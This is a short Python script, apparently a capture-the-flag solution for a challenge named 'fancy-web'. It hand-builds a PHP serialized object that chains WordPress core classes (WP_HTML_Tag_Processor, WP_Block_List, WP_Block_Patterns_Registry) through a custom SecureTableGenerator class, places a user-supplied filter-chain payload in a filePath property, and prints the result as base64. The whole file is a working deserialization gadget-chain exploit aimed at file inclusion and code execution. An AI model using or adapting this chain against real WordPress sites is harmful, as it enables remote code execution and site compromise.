# Pure-python PHP serializer for the fancy-web WP-core POP chain.
import base64
def s_null(): return b'N;'
def s_int(i): return b'i:%d;' % i
def s_str(s):
    b = s.encode() if isinstance(s, str) else s
    return b's:%d:"%s";' % (len(b), b)
def s_arr(pairs):
    return b'a:%d:{' % len(pairs) + b''.join(k+v for k,v in pairs) + b'}'
def s_obj(cls, props):
    cb = cls.encode()
    return b'O:%d:"%s":%d:{' % (len(cb), cb, len(props)) + b''.join(k+v for k,v in props) + b'}'
def priv(cls, name): return s_str(b'\x00'+cls.encode()+b'\x00'+name.encode())

def build_blob(filter_chain):
    registry = s_obj('WP_Block_Patterns_Registry', [
        (s_str('registered_patterns'),
         s_arr([(s_str('test'), s_arr([(s_str('filePath'), s_str(filter_chain))]))]))])
    block_list = s_obj('WP_Block_List', [
        (s_str('blocks'), s_arr([(s_str('class'),
            s_arr([(s_str('blockName'), s_str('test')), (s_str('a'), s_str('a'))]))])),
        (s_str('registry'), registry)])
    tagproc = s_obj('WP_HTML_Tag_Processor', [
        (s_str('html'), s_str('foobar')),
        (s_str('parsing_namespace'), s_str('html')),
        (s_str('attributes'), block_list),
        (s_str('classname_updates'), s_arr([(s_int(0), s_int(1))]))])
    secure = s_obj('SecureTableGenerator', [
        (priv('SecureTableGenerator','data'), s_null()),
        (priv('SecureTableGenerator','headers'), s_null()),
        (priv('SecureTableGenerator','tableClass'), s_null()),
        (priv('SecureTableGenerator','allowedTags'), s_arr([(s_int(0), tagproc)]))])
    return secure

if __name__ == '__main__':
    import sys
    sys.stdout.write(base64.b64encode(build_blob(sys.argv[1])).decode())
